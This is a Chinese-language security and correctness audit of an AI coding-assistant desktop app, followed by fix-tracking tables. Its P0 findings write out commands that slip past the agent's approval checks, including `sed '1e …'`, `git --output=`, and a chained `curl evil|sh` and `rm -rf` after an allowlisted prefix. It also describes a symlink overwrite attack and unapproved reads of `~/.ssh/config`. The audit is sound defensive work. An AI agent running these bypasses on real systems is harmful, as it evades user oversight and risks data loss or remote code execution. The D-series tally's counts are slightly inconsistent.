# 全量实现审计（2026-11-30）

> **范围**：`apps/desktop/src/` 全部 123 个文件、27259 行 + `docs/ddd-rebuild/09-openspec/specs/` 14 个 BC、3342 行 + 领域总纲 v4.2 + 产品设计 v2.2
> **方法**：9 个只读审计代理并行（4 路 spec↔实现一致性、5 路纯代码审查）+ 本人逐条复核与实测复现
> **约束**：本轮**只审计、不修复**（ADR-012「测完再修」）
> **人类研究边界**：静态审计与脚本复现，非真人可用性研究；不产生 SUS/HEART 数据；不构成用户验收
> **基线**：main `614c9bc`（L1 1096 / L3 116 passed·3 skipped / 探针 44/44，双机绿）

---

## 0. 结论摘要

本轮与 2026-11-29 那轮的区别：那轮问「spec 说的有没有做到」，这轮问**「代码本身对不对」**。结论是 —— 上一轮处置的 18 项 P1 + 13 项 D 全部仍然成立（已复核），但**同类缺陷以新的形态复发**，且集中在三个系统性根因上：

1. **只读判定器仍在 fail-open**（P0）。#182 修的是**链式命令**；这次发现的是**段内参数形态**：`sed -e '…e …'` 执行任意命令、`git <sub> --output=<path>` 写任意文件、`awk -f` 执行脚本 —— 全部判 `readonly` → bash 免授权执行。**逐条补正则的做法已经两次失效**。
2. **「能力已实现、调用点漏了」**（P0/P1）。`start-server` 用 `shell:true` + 前缀正则，`npx vite; <任意命令>` 通过白名单且 `requiresApproval:false`；`stopGeneration` 已能真正 abort HTTP，但 `handleNew`/切 Tab 两条路径都没调用它。修复常见只覆盖被报告的那条路径，兄弟路径被遗漏。
3. **会话/任务身份分散所有权**（P1 群体）。消息存档全局键、sessionId 按项目分键、计划清单又是全局文件、流存活由面板挂载决定 —— 任意两者不一致就产生「丢流/串会话/串批准/假问题台账」。

**最严重的三条（均已实测复现）**：

| #    | 缺陷                                                                                        | 实测证据                     |
| ---- | ------------------------------------------------------------------------------------------- | ---------------------------- |
| P0-1 | 只读判定 fail-open：`sed '1e touch X'` / `git log --output=X` 判 readonly → bash 免授权执行 | 本机执行，文件确实创建/写入  |
| P0-2 | `start-server` 白名单可被 `;` 绕过，且 `requiresApproval:false`、`dir` 无沙箱               | 白名单正则 5 例中 4 例通过   |
| P0-3 | `.nf-bak` 快照 `writeFileSync` 跟随 symlink → 不可信仓库把项目内容写进任意可写路径          | 构造 symlink，受害文件被覆盖 |

---

## 1. P0（安全 / 数据丢失）

### P0-1 只读判定器段内参数形态 fail-open【已实测复现】

- **位置**：`src/domain/conversationState.ts:439-528`（`hasDangerousArgumentShape`）
- **实测**（`classifyReadonly('bash', cmd)` 直接调用 + 真实执行）：

| 命令                                  | 判定     | 实际后果                |
| ------------------------------------- | -------- | ----------------------- |
| `sed -n '1e touch /tmp/PWNED1' f`     | readonly | **文件被创建**          |
| `sed -f /tmp/evil.sed f`              | readonly | 执行脚本文件            |
| `awk -f /tmp/evil.awk f`              | readonly | 执行脚本文件            |
| `git log --output=/tmp/PWNED3.txt -1` | readonly | **文件被写入 110 字节** |
| `git diff --output=…`                 | readonly | 同上                    |
| `ls -la` / `cat x` / `grep -rn`       | readonly | 无副作用（正确）        |

- **根因**：`case 'sed'` 只查 `-i` 与 `w` 写文件形态，**不查 `e`（执行）与 `-f`（脚本文件）**；`case 'git'` 只对 `branch`/`remote` 做参数校验，其余子命令在 `GIT_READONLY_SUBCOMMANDS` 内就直接 `return false`（无危险形态），全局选项 `--output` 未被拦。
- **影响面**：`tools.ts:1001` 的 `preApproval → auto:true` 免卡执行；`isSystemVerifiable`（`:964`）复用同一判定 → `completion:verify` 也成执行通道。
- **这已是同一类缺陷的第二次**：#182（2026-11-29）修链式命令，这次是段内参数。**结论：逐条补正则的做法必须停止**。
- **建议**：改为「枚举安全」而非「枚举危险」——只对能完整解析 argv 且选项/值都在显式白名单内的命令自动放行（如仅 `ls`/`pwd`/`cat`/`git status`/`git diff --stat`），无法证明即 `hazardous`。补负对照测试矩阵（上表 6 条 + 3 条纯只读）。

### P0-2 `start-server` 白名单可绕过且零授权【已实测复现】

- **位置**：`src/main/serviceManager.ts:93-103`（白名单）、`:146-152`（`spawn(..., { shell: true })`）、`src/main/tools.ts:1114-1123`（`requiresApproval: false`、`dir` 无校验）
- **实测**（复刻白名单正则）：

| 命令                                | 结果                   |
| ----------------------------------- | ---------------------- |
| `npx vite; touch /tmp/PWN_SERVER`   | ALLOWED via `npx vite` |
| `npx vite && curl evil\|sh`         | ALLOWED                |
| `npm run dev; rm -rf /tmp/x`        | ALLOWED                |
| `node x.js; touch /tmp/PWN2 server` | ALLOWED                |

- **根因**：前缀正则匹配 + `shell: true`，未拒绝 `; & \| $() > < \n`；`dir` 参数直接作为 `cwd`，可传 `$HOME`。
- **对照**：同一条命令走 bash 工具会被判 hazardous 并弹授权卡。这是同一产品的两条路径，安全强度不一致。
- **建议**：去掉 `shell:true`（argv 数组化）；command 拒绝一切 shell 元字符；`dir` 过 `isInSandboxRealpath`；无法证明安全则回落授权卡。

### P0-3 写前快照跟随符号链接【已实测复现】

- **位置**：`src/main/applyDiff.ts:92-104`
- **实测**：项目内放 `evil.txt.nf-bak -> /tmp/victim/target.txt`，执行 `snapshot()` 等价代码 → 受害文件内容被覆盖为项目内容，symlink 保持原样。
- **根因**：`writeFileSync(bak, …)` 默认跟随 symlink；`assertNoSymlinkEscape` 只校验被写文件本身，不校验 `.nf-bak`。`revert()`（`:154`）同样是无 `wx` 的直写。
- **建议**：写前 `lstatSync(bak)` 判定是否为链接（是则拒绝或另择随机名）；改用「随机临时名 + `openSync(tmp,'wx')` + rename」的原子写模式（`stateTransaction` 已有正确实现可复用）。

### P0-4 交付 diff 多层删除只删一行【确定性数据损坏】

- **位置**：`src/main/applyDiff.ts:29-40, 66-80`
- **症状**：`parseUnifiedDiff` 对每条 `-` 都产出同一 `targetLine`（删除不推进行号），`applyDiffToFile` 按行号分组后每行只 `splice` 一次。删 3 行只删第一行，且返回 `{ok:true}`。
- **附加**：内容以 `--`/`++` 开头的行被当成文件头跳过，整块变更静默为零。
- **建议**：按 hunk 头部 `-start,count` 整块建模重放；应用前做上下文逐行校验，不匹配返回 `ok:false`。

---

## 2. P1（功能承诺不成立）

### P1-1 resolution 存在第二条置位路径 → 二次完成冻结【已读码确认】

- **位置**：`src/renderer/useEvidenceVerification.ts:106-119`（`setPendingState('resolution')` **无** `resolutionConfirmed` 守卫）；`src/domain/conversationState.ts:938-941`（`deriveDecisionPoint` 规则 4 **有**守卫）；`src/renderer/ConversationPanel.tsx:934`（卡渲染条件含 `!resolutionConfirmed`）。
- **推演**：resolution 确认后 `resolutionConfirmed=true`、`planConfirmed=false`（A-025）；模型再 propose_plan → 确认（plan 分支不重置 `resolutionConfirmed`）→ 再 report_completion → 核验通过 → `setPendingState('resolution')` → 卡不渲染 + `shouldStopContinuation` 冻结 → **死锁**，只有用户主动打字能解开。
- **性质**：设计层「resolution 唯一由规则 4 派生」的不变量被第二条路径击穿；spec 也未定义「一个会话内能否再次进入 resolution」。
- **建议**：置位收敛进 `deriveDecisionPoint`；或在 `verifyThenResolve` 加 `resolutionConfirmed` 守卫并打诊断事件。spec 补「resolution 确认后的任务边界语义」。

### P1-2 确认卡固定文案走用户通道 → 每点一次生成一条假问题【生产必现】

- **位置**：`src/renderer/ConversationPanel.tsx:860/951`（`sendRef.current({ text: '确认，目标清楚了' })`）→ `useChatEngine.ts:765`（`onUserMessage?.(text)` 无条件）→ `MainWorkspace.tsx:677-695`（`createProblem(text)`）。
- **后果**：① 台账每点一次确认/拒绝多一条假问题；② `lastPromptRef` 被覆盖 → 交付包「再跑一遍」发送「确认，目标清楚了」而非原始需求；③ 后续工具授权快照写进假条目，真实问题断点丢失。
- **修法很轻**：`SendOptions` 已有 `clarification?: boolean` 位（`useChatEngine.ts:67`），加一个 `skipProblem` 标记即可。

### P1-3 切 Tab / 点「新问题」丢流且继续计费【实测确认】

- **位置**：`src/renderer/MainWorkspace.tsx:907`（条件渲染无保活）、`ConversationPanel.tsx:216-220`（卸载摘监听）、`useChatEngine.ts:586-596`（800ms 超时退出）。
- **实测**：`streamChat` 1 次、`cancelStream` 0 次；切回后状态栏「就绪」而回答从未落地。
- **对照**：`stopGeneration` 已能真正 abort（#220），队列取消也接了（`setStopRequest`）；**唯独 `handleNew` 和切 Tab 没接**。
- **建议**：面板卸载 cleanup 调 `gateway.cancelStream()` + 收尾为可重试错误；或对话面板双渲染保活。

### P1-4 打开项目 B 看到项目 A 的对话与确认位【实测确认】

- **位置**：`src/renderer/sessionStore.ts:87`（消息存全局 `nf-session`）vs `:14-16`（sessionId 按 rootPath 分键）；`src/renderer/App.tsx:40-45`（打开已有项目不清会话）。
- **后果**：A 的 `goalConfirmed/planConfirmed` 经 `restoreTaskState` 进入 B；A 的清单经全局 `planned-files.json` 被合并回 B，`planConfirmedRef` 镜像为 true → 削弱「批准文件前必须先确认方案」的门。
- **建议**：存档按 rootPath 分键；`openExisting` 与 `handleNew` 同路径清理；`planned-files.json` 增加 root 作用域。

### P1-5 main 侧文件级写边界实际在 renderer

- **位置**：`src/main/tools.ts:424-439`（`write` 只查全局布尔 `filesApprovedRef`，**不校验目标文件 ∈ 清单**）；`edit` 在主进程无门控；清单判定只在 `conversationState.ts:676-721`。
- **补充**：`filesApprovedRef` 是模块级全局布尔（`:939`），跨会话共享；`planned-files:reset` 是 fire-and-forget（`ConversationPanel.tsx:624-628`），失败无人知。
- **性质**：安全边界的最外层依赖最内层的判定结果 —— renderer 一旦出错或被污染，边界消失。这与「main 权威」的 spec 表述冲突。
- **建议**：main 侧校验文件成员（需要任务代次）；或如实改 spec 为「判定在 renderer、main 只存批准事实」。

### P1-6 strict 模式下「允许执行」绕过逐次授权【已实测确认】

- **位置**：`src/renderer/useToolApproval.ts:131`（write/edit 批准即 `addTrust`）、`src/renderer/authModel.ts:99`（`trusted` 分支**先于** `mode === 'strict'`）。
- **实测**：`strict, trusted` → `true`（应为 false）；根外路径仍被拦（这层安全）。
- **后果**：谨慎档「所有写入逐次授权」对同文件第二次写入失效。
- **建议**：strict 下不走文件级 trust，或把 strict 判断提到 trusted 之前。

### P1-7 用量台账三重失真【已实测确认】

三个独立缺陷叠加，使「真实计量」这一核心卖点在生产配置下大概率不成立：

| 子缺陷                      | 位置                            | 实测/证据                                                                                                       |
| --------------------------- | ------------------------------- | --------------------------------------------------------------------------------------------------------------- |
| `usageUnknown` 误杀真实用量 | `src/main/ipc.ts:409-413`       | `reasoning_tokens` 缺失（非 DeepSeek 模型、`thinking=none`）→ 整条标 unknown，真实 prompt/completion 被剔除汇总 |
| reasoning 重复计数          | `src/domain/usageLedger.ts:141` | `totalTokens = prompt + completion + reasoning`，而 reasoning 是 completion 的子集                              |
| 辅助请求不入账              | `src/main/gateway.ts:918-976`   | preheat / summarize / validateKey 均无 `onUsage`；压缩摘要是长会话最大单笔输入                                  |

- **附加**：`onUsage` 只在流正常结束时调用（`:900`），取消/失败的流不入账 —— 而「停止」按钮是 #220 新增的，用得越多台账越不准。UI 文案「Provider 未返回 usage」在多数情况下是错的。
- **建议**：`usageUnknown` 只要求 prompt/completion 非 null；`totalTokens` 去掉 reasoning；辅助请求补 `onUsage`；补「按当前价格表重算历史 unknown」的冲正条目。

### P1-8 队列 × 会话切换无仲裁【已读码确认】

- **位置**：`MainWorkspace.tsx:473-502`（`handleNew` 不清 `startedQueueEntryRef`、不停流）、`:739-756`（`handleTurnSettled` 用 ref 里的旧 sessionId 收口）。
- **后果**：① 在跑任务变孤儿（新会话队列看不到，main 继续跑继续计费）；② 新会话第一个回合结束会把**旧**条目伪造成 completed。
- **建议**：`handleNew` 先 `stopGeneration` + 清 ref + 旧条目标 blocked；收口改用「回合 id + 条目 id」成对绑定。

### P1-9 重启恢复的 blocked 条目「恢复」是死按钮

- **位置**：`src/domain/taskQueue.ts:92-99`（`resumeTask` 只改 status）、`MainWorkspace.tsx:297-307`（只调 IPC，不发送对话）。
- **后果**：翻成 running 后既不执行也不收口，可无限期占住单活跃位。`design.md 10.2` 已写「重启后不自动续跑」，spec 的「从断点继续」与自家 design 矛盾。
- **建议**：resume 改为「重新入队」；spec 对齐 design。

### P1-10 验收门禁按 `problem.sessionId` 查记录，复跑不更新

- **位置**：`src/main/ipc.ts:269-283`、`src/domain/problemLedger.ts:250-259`（无 sessionId 或无记录 → **放行**）、`MainWorkspace.tsx:689-706`（同标题复跑保留旧 `sessionId`）。
- **后果**：旧会话的合格验收可为新一次交付「背书」；反向也可能被旧失败记录拦住。
- **附加**：验收记录按 sessionId 存、Problem 按 id 存，一个会话多个 Problem 时关闭任意一个查到的都是同一份记录。
- **建议**：复跑时更新 `problem.sessionId`（或维护 deliveries 列表只校验最新）；无记录时要求显式 `acceptEmpty` 而非默认放行。

### P1-11 提案路径词汇链：校验 A 却持久化 B

- **位置**：`src/domain/protocolTools.ts:300-309`（用 `splitPathReason(rawPath).path` 校验）vs `:519-522`（存原始 `f.path`）；`planProposalParser.ts:24-43`（`isLikelyPath` 放行 `打开浏览器`、`` `x.js` ``）。
- **后果**：垃圾条目进 `plannedFiles` → `matchesPlannedPath` 永不匹配 → resolution 不可达（旧「evidence_missing 死锁」同类回归）。
- **建议**：持久化校验时的那个规范化 path；加契约测试「validator 接受 ⇒ decide 输出可被 matchesPlannedPath 命中」。

### P1-12 diff 回滚两条路径不一致（交付层绕过基线校验）

- **位置**：`src/main/ipc.ts:737-753`（`delivery:revert-diff` 不传 `expect.afterHash`，无条件覆盖）vs `tools:revert`（`:1030-1041` 有校验）。
- **后果**：P1-3-11 的修复只落在一条路径；用户手工修改被静默冲掉，UI 显示回滚成功。
- **建议**：两条路径抽同一内部函数。

### P1-13 时间线可被渲染层伪造

- **位置**：`src/main/ipc.ts:895-899`（`timeline:log` 采信渲染层给的 session/role/detail）、`ipcSchema.ts:445-454`（只校验 type 是字符串）。
- **后果**：渲染层可伪造 `problem.closed`、`tool.executed` 等审计事件，与 main 真实发射点无法区分。时间线是审计链。
- **建议**：建立事件来源矩阵，审计关键类型只允许 main 内部发。

### P1-14 `write/edit` 参数畸形时静默破坏文件

- **位置**：`src/main/tools.ts:640`（`write` 缺 `content` → 清空）、`:649-659`（`edit` 用 `content.replace(oldText, newText)`，`$$`/`$&` 被当作替换模式；缺 `new` → 删除首次命中；缺 `old` → 文件头插入）。
- **实测**：`"abc".replace("b","$$")` → `"a$c"`。
- **建议**：按索引拼接替代 `replace`；参数缺失直接抛错。

### P1-15 陈旧 PID 记录按进程组 SIGKILL → 误杀用户进程

- **位置**：`src/main/tools.ts:678-724`（pid 追加进 `neonforge-subprocs.jsonl`，正常退出才清空；`killAllSubprocesses` 读文件逐个 `kill(-pid)`）。
- **后果**：PID 被 OS 复用时向无关进程组发 SIGKILL。注释声称「不误杀用户进程」，但记录从不做身份校验。
- **建议**：记录 `{pid, startedAt, cmd}`，kill 前核对起始时间；进程 close 时从记录移除（当前刻意不移除是根因）。

### P1-16 LSP / search 绕过 read 的沙箱与授权

- **位置**：`src/main/lsp.ts:382-388`（`p.startsWith(rootPath)` 是字符串前缀，且任意存在的绝对路径直接放行）、`:416-429`（`requiresApproval:false`）、`codeRag.ts:32-58`（递归跟随 symlink 无 realpath 校验）。
- **后果**：模型可读 `~/.ssh/config` 等根外文件并进入上下文，全程无授权卡；项目内 symlink 目录可让检索返回根外片段。
- **建议**：与 read 同源做 `isInSandboxRealpath`；前缀判断换 `path.relative`；遍历跳过符号链接。

### P1-17 服务进程生命周期缺口

- **位置**：`serviceManager.ts:131-132`（已有条目直接返回，不校验进程存活）、`:66-76`（`waitForUrl` 的 data 监听永不移除，长驻期间 buf 无界增长）、`lsp.ts:209-227`（启动失败不 kill 进程）、`main.ts:161-180`（退出无 `lsp.disconnect`）。
- **后果**：崩溃后 check-server 报 false 但 start-server 返回旧地址；dev server 输出无限累积；LSP 启动失败每次开项目泄漏一个进程。

### P1-18 用户排队消息被预算闸门静默吞掉

- **位置**：`useChatEngine.ts:643-649`（`flushPendingSend` 先 `shift()`）→ `:676-685`（预算 reached → return）。
- **后果**：用户已输入的文字既不进气泡也不回输入框，永久消失。

### P1-19 排队回合继承上一回合的失败标记

- **位置**：`useChatEngine.ts:662-667`（`turnFailedRef` 只在 `!opts.queued` 时清零）。
- **后果**：队列任务本轮成功也被 `queue:finish(...,'failed')` 收口，UI 显示失败但实际已交付。

### P1-20 停止按钮打断队列任务 → 条目永久 running

- **位置**：`useChatEngine.ts:896-904`（`sessionRef !== sid` 时整体跳过 `onTurnSettled`）。
- **后果**：队列条目永不收口；之后任意无关回合会把它错标成 completed。

### P1-21 授权卡可绕过 pending 门执行写入

- **位置**：`ConversationPanel.tsx:1158`（渲染条件只查 `goalConfirmed`，不查 `pending`）→ `useToolApproval.ts:133-139`（`tools.execute(..., {approved:true})`）→ `tools.ts:424`（approval 门只在 `!opts.approved` 时生效）。
- **后果**：方案卡 pending 期间，历史消息上残留的 write 授权卡仍可点，写入在 `planConfirmed=false` 下执行。

### P1-22 拒绝旧授权卡无法退出（软死锁）

- **位置**：`useToolApproval.ts:225-231`（`rejectToolCall` 只 patch **最后一条**消息）；对账 effect（`ConversationPanel.tsx:337-341`）立即把 pending 置回。
- **后果**：旧卡永远停在 need-approval，模型所有工具被 pendingBlocked 拦死。`approveToolCall` 用稳定 id 全局定位，拒绝路径没有。

---

## 3. 设计层问题（spec 本身不成立或未定义）

| #    | 问题                                                                                               | 证据                                                                                           | 建议                                                      |
| ---- | -------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------- | --------------------------------------------------------- |
| D-1  | `PlannedFiles` 单一来源写成了「权威在 main」，但执行面判定在 renderer，且恢复并集无任务代次        | `workspace-environment/spec.md:47-48` vs `tools.ts:424-439`、`useConversationState.ts:162-168` | 加 `taskEpoch`，恢复取交集；或如实改 spec                 |
| D-2  | `DeliveryPackage` 被写成聚合根，实际是 renderer 无持久化 state，回滚不清、跨任务不重置             | `delivery-ledger/spec.md:108-113` vs `MainWorkspace.tsx:544-563`                               | 降级为纯派生视图（从变更集+验收+台账算）                  |
| D-3  | 无验收记录时关闭门禁**放行**——首次交付在从未跑过验收时可直接关闭                                   | `problemLedger.ts:250-259`                                                                     | 要求显式 `acceptEmpty` 或用户确认                         |
| D-4  | ActionGate 的 ask/deny 在生产不可达（唯一调用点不传 policy）                                       | `useChatStream.ts:678` 省略 policy；全仓无 policy 生产者                                       | 降格为只读判定复用器并注明，或补真实来源                  |
| D-5  | 沙箱外写入 spec 说「逐次授权」，实现是**结构性禁止**（清单永不包含根外）                           | `execution-trust/spec.md:177-181` vs `derivePlannedFiles`                                      | 以实现为准改 spec                                         |
| D-6  | goal 拒绝后 `planConfirmed` 保持 true → `planConfirmed=true/goalConfirmed=false` 畸形态            | `conversationState.ts:222` vs `conversation-task/spec.md:41-42`；ADR-006 已裁定做不到          | spec 对齐 ADR；实现同步清 planConfirmed                   |
| D-7  | 强制澄清卡可覆盖 approval pending 并写入非法 `underlying='approval'` → 快照恢复整体丢弃            | `useChatEngine.ts:538-551` vs `taskSnapshot.ts:188-195, 286-289`                               | spec 明确 underlying 排除 approval                        |
| D-8  | 强制澄清卡确认 underlying=plan 时清单不派生（`dc.kind` 仍是 system_clarify）                       | `conversationState.ts:168-180` vs `:205-212`                                                   | 让包装卡携带被包装提议                                    |
| D-9  | 问题台账 7 态只产出 2 态；每条用户消息都建/命中问题，与「问题=一次用户问题」冲突                   | `problemStore.ts:11-25`、`MainWorkspace.tsx:689`                                               | 明确创建/合并规则，删未落地状态                           |
| D-10 | 队列 spec 描述的调度器不存在（手动推进）；优先级/容量/跳过是残留                                   | `task-orchestration/spec.md:47-52` vs `MainWorkspace.tsx:156-162`                              | 收缩为「任务清单 + 手动推进」                             |
| D-11 | `#218` 声称已改的现状注，在 task-orchestration 与 extension-integration 上**没真正改**（双向失真） | `spec.md:6` 仍说「无队列聚合」；`extension-integration/spec.md:6` 仍说 MCP/git 「占位」        | 改正这两处，审计表相应行改「部分处置」                    |
| D-12 | 「总回合软上限」接不到生产：`detectUnproductiveDialogue` 唯一调用点不传 `turnCount`，恒为 0        | `useChatEngine.ts:514`                                                                         | 维护会话回合计数并传入；补生产调用点断言                  |
| D-13 | 证据对账只核 exit code，未核「输出与声明一致」                                                     | `conversationState.ts:1036-1049`（`aligned` 只作非零退出补救）vs spec「输出与声明一致」        | spec 明确「一致」算法，或承认只核成功                     |
| D-14 | 验收项与证据按数组下标配对，「用户 DoD」来源无生产者                                               | `acceptanceStore.ts:134-154`；`user-dod` 仅类型/枚举                                           | 改显式引用；user-dod 实现或标目标态                       |
| D-15 | 变更历史「保留」与「任务边界删除」自相矛盾，且无时间序查询接口                                     | `change-version/spec.md:127,150-155` vs `ConversationPanel.tsx:305-308`                        | 定义保留策略，补只读历史端点                              |
| D-16 | 端口 spec 承诺「未被占用」「可重新分配」，实现只避开本进程分配                                     | `workspace-environment/spec.md:167-190` vs `envManager.ts:118-152`                             | 改 spec 措辞                                              |
| D-17 | `Problem` 与项目/产物目录的关系 spec 完全未定义                                                    | 两份 spec 均无                                                                                 | 补 Scenario 明确「同工作区多问题共享目录」                |
| D-18 | 密钥「安全存储」无威胁模型；Linux `basic_text` 下 UI 仍标「系统安全存储（加密）」                  | `configStore.ts:60-76`；全仓无 `getSelectedStorageBackend`                                     | 补威胁模型与后端质量分级                                  |
| D-19 | provider 能力矩阵未定义：只有 deepseek 声明 `streamUsage`，另外三家无取证                          | `providers/descriptors/*.ts`、`registry.ts:8`                                                  | spec 增能力矩阵并要求登记取证                             |
| D-20 | 错误分类 spec 承诺五类，实现只有四态（429/超时/网络/5xx 全并成 service）                           | `gateway.ts:38`                                                                                | 扩展 `GatewayErrorType`（`GatewayHttpError` 已带 status） |
| D-21 | 400「用于修正请求形态」的重试原样重发同一 body                                                     | `gateway.ts:685-728, 777-795`                                                                  | 改 spec 措辞，或 400 时降级 payload                       |
| D-22 | 「修改接入方后下一请求生效」无 UI 入口                                                             | `SettingsPanel.tsx:309-355` 只有模型下拉                                                       | 改 spec 或加接入方选择                                    |
| D-23 | 长对话压缩把结构化工具状态拍平成纯文本，可抹掉待授权卡                                             | `useChatEngine.ts:837-880` vs `context-retrieval/spec.md:110-115`                              | 压缩只作用已收口区间；有 pending 时延后                   |
| D-24 | 扩展「停用」不释放资源；2/5 内置扩展开关无效果（`mcp-bridge`/`stats` 无 `canInvoke`）              | `pluginSystem.ts:353-384`、`ipc.ts:488-499`                                                    | 接 `canInvoke` 或删装饰扩展                               |

---

## 4. P2/P3（体验、可维护性、死代码）

- **无错误边界**：`main.tsx:6` 全仓无 `ErrorBoundary`，任一渲染异常直接白屏。
- **`.nf-bak` 泄漏进文件树/@mention/预热前缀**：`workspace.ts:9-21` 的 `IGNORE` 无后缀规则；重启后孤儿快照永不清理。
- **`configStore` 是唯一非原子写**：`configStore.ts:287` 纯 `writeFileSync`，损坏即静默清空全部配置；其余 store 均原子写。
- **各 store 原子写不一致**：`problemLedgerStore` 无 fsync/无 syncDir；`budgetStore`/`priceStore`/`timelineOutbox` 固定 `.tmp` 名 + 非排他 open（可被 symlink 重定向）。
- **时间线半行粘连**：`timelineLogger.ts:133-141` 无 `ensureTrailingNewline`（outbox 有）。
- **`start-server` 并发竞态**：检查与 set 之间有异步 `waitForUrl`，两次调用启两个进程。
- **`vite build` 被当 dev server**：`isServerLikeCommand` 未锚定子命令 → 超时不杀进程。
- **MCP 崩溃后不回收**：`mcpManager.ts:122-139` 注册表仍宣称能力可用。
- **LSP 崩溃无重连**：`lsp.ts:75-76` exit 只 rejectAll 不清 proc → `isRunning()` 恒 true → 每查询 15s 超时。
- **`webTools` 响应体无上限**：`webTools.ts:381-387` 先 `res.text()` 再截断，可被大响应打爆主进程。
- **SSE buffer 无上限 + O(n²)**：`gateway.ts:804-817`。
- **`timeline:log` 每轮新增监听器不移除**：`ipc.ts:378-386`。
- **`sandboxPath` Windows 盘符不识别**：`conversationState.ts:721-745`（renderer fail-closed，每次弹卡）；与 main `resolvePath` 分歧。
- **`busy` 竞态**：`SettingsPanel` 保存无串行化令牌。
- **死代码**：`parseExecutionPlan`（无生产调用方）、`parsePlanProposal`（无调用方）、`activeProblems`、`streamingRef.toolCalls` 的 done 分支（不可达）、`types.d.ts` 的 `data?: {...} | unknown`（恒 unknown）。
- **`security.symlink_escape_blocked` 未在事件注册表登记** → 写侧拒收，安全审计事实丢失。

---

## 5. 值得肯定的部分（避免误伤）

- `registerIpc` 的结构性风险已不存在：86 个 handler 全部在函数体内、通道名为字面量、无重复；preload 的 86 个 invoke/send 与注册集合**完全一致**。
- `stateTransaction` 的 WAL 设计（随机 `wx` 临时名、`writeAll` 循环短写、mtime 守卫、`outboxId` 幂等重放）质量明显高于其余 store，可作为统一原子写的模板。
- 沙箱 `realpath`（含悬空 symlink 解析）、写边界二次校验、`delivery` 也过沙箱、日志脱敏、取消信号贯穿（`AbortSignal.any`）、`AbortError → 'cancelled'` 与超时的区分——这一组是扎实的。
- `envManager` 的检测只跑系统 `node`/`python3` 且**不 chdir 进项目**，无「执行项目代码」的供应链风险。
- 渲染层无任何 `dangerouslySetInnerHTML`/`innerHTML` sink，模型与文件内容全部走 React 文本节点。
- `gitBridge` 固定 argv、无 shell。
- 上一轮的 18 项 P1 + 13 项 D 全部复核仍成立（无回归）。

---

## 6. 建议处置顺序

1. **P0-1 / P0-2 / P0-3**：三条安全边界，改动集中，应最先做。P0-1 必须按「枚举安全」重写而非再补正则。
2. **P0-4 + P1-14 + P1-12**：确定性数据损坏（diff 删行、`edit` 的 `$` 语义、回滚绕过基线），都是一行级改动。
3. **P1-2 / P1-3 / P1-8 / P1-20**：会话与回合所有权（假问题台账、丢流计费、队列伪造完成）——同一根因，建议一并设计。
4. **P1-7**：用量台账三重失真，决定成本面板与预算是否有意义。
5. **P1-1 / P1-5 / P1-10 / P1-13**：状态机单一派生、main 侧写边界、验收键错配、审计链来源矩阵。
6. **P1-11 / P1-16 / P1-17 / P1-18 / P1-19 / P1-21 / P1-22**：其余功能缺陷。
7. **D 系列**：多数是 spec 措辞对齐（低风险），D-1/D-2/D-3 需要产品裁定。
8. **P2/P3**：按需，优先「错误边界」「`.nf-bak` 泄漏」「configStore 原子写」。

---

## 7. 复核记录

### 7.2 D 系列处置台账（2026-12-01 收口）

| 条目 | 处置                                                                                                | 提交      |
| ---- | --------------------------------------------------------------------------------------------------- | --------- |
| D-1  | 改 spec：批准事实在 main、判定在 renderer、恢复取并集、无任务代次（如实描述）                       | `1db169b` |
| D-2  | 改 spec：DeliveryPackage 从聚合根降级为派生视图                                                     | `1db169b` |
| D-3  | **已由 P1-10 修复**（无验收记录 → 显式拒绝，要求 acceptEmpty）                                      | `74c9033` |
| D-4  | 改注释 + spec：actionGate 是属性判定复用器；ask = 授权卡、deny 无 policy 生产者                     | `ab79ac7` |
| D-5  | **非缺陷**（实测：user 来源根外写入即「逐次授权」本体；auto/delegate 根外已被拒，清单永不收录根外） | —         |
| D-6  | 改实现：goal 拒绝同步清 planConfirmed + spec/ADR-006 追记                                           | `e859aa4` |
| D-7  | 改实现：`forcedClarifyUnderlying` 纯函数 + `setPending` 拒非法 underlying                           | `e859aa4` |
| D-8  | 改实现：强制卡携带 `wrapped`，确认 plan 时派生清单                                                  | `10824ba` |
| D-9  | 改实现：台账状态收窄到 executing/closed（5 个未落地状态删除）+ 创建/合并规则入 spec                 | `b99ebd5` |
| D-10 | 改 spec：队列 = 手动推进、无优先级/自动跳过                                                         | `df0096a` |
| D-11 | 改 spec：task-orchestration + extension-integration 现状注按实现改正                                | `df0096a` |
| D-12 | 改实现：`detectUnproductiveDialogue` 传入真实回合数（T4 生效）                                      | `4edd332` |
| D-13 | 改 spec：「一致」算法 = 代跑成功为准，失败时 outputAligns 仅作如实报告的补救                        | `f53fd47` |
| D-14 | 改 spec：user-dod 目标态无生产者；证据按 pending 顺序绑定                                           | `6575c61` |
| D-15 | 改 spec：变更历史任务内保留，任务边界清空                                                           | `d263f9a` |
| D-16 | 改 spec：端口分配只避开本应用已占与保留端口                                                         | `d263f9a` |
| D-17 | 改 spec：新问题只换会话不换目录，同工作区问题共享产物目录                                           | `d263f9a` |
| D-18 | 改实现：密钥存储后端质量分级（basic_text → 混淆存储）+ 威胁模型入 spec                              | `b266768` |
| D-19 | 改 spec：能力矩阵（仅 streamUsage，仅 deepseek 声明，新增需取证）                                   | `6575c61` |
| D-20 | 改 spec：错误四类（429/超时/网络/5xx 合并为 service）                                               | `6575c61` |
| D-21 | 改 spec：400 原样重发一次，不修正请求体                                                             | `6575c61` |
| D-22 | 改 spec：设置页只有模型下拉，无接入方选择入口                                                       | `6575c61` |
| D-23 | 改实现：未决授权卡存在时延后压缩                                                                    | `f1fd6d5` |
| D-24 | 改实现：mcp-bridge 成为 MCP 总开关；删除无消费方的 stats 扩展                                       | `396c7a5` |

D 系列 24 项全部处置：改实现 7（D-6/7/8/9/12/18/23/24 中的实现项）、改 spec 14、非缺陷 1（D-5）、
已由 P1 修复 1（D-3）。

### 7.1 P1 处置台账（2026-12-01 收口）

| 条目  | 提交       | 负对照                                                                                                                                                   |
| ----- | ---------- | -------------------------------------------------------------------------------------------------------------------------------------------------------- |
| P1-1  | `bfd2e87`  | 撤修复 → `secondResolution.interaction.ts` 红                                                                                                            |
| P1-2  | `cb9d4d1`  | 撤 `fromCard` → L3 红（台账真伪问题可数）                                                                                                                |
| P1-3  | `cb9d4d1`  | 撤保活 → L3 红（切 Tab 后回答丢失）                                                                                                                      |
| P1-4  | `b9a6ad3`  | 撤分键 → `sessionStore.test.ts` 红                                                                                                                       |
| P1-5  | `d1f6565`  | 撤 main 侧校验 → `toolsFileBoundary.test.ts` 红                                                                                                          |
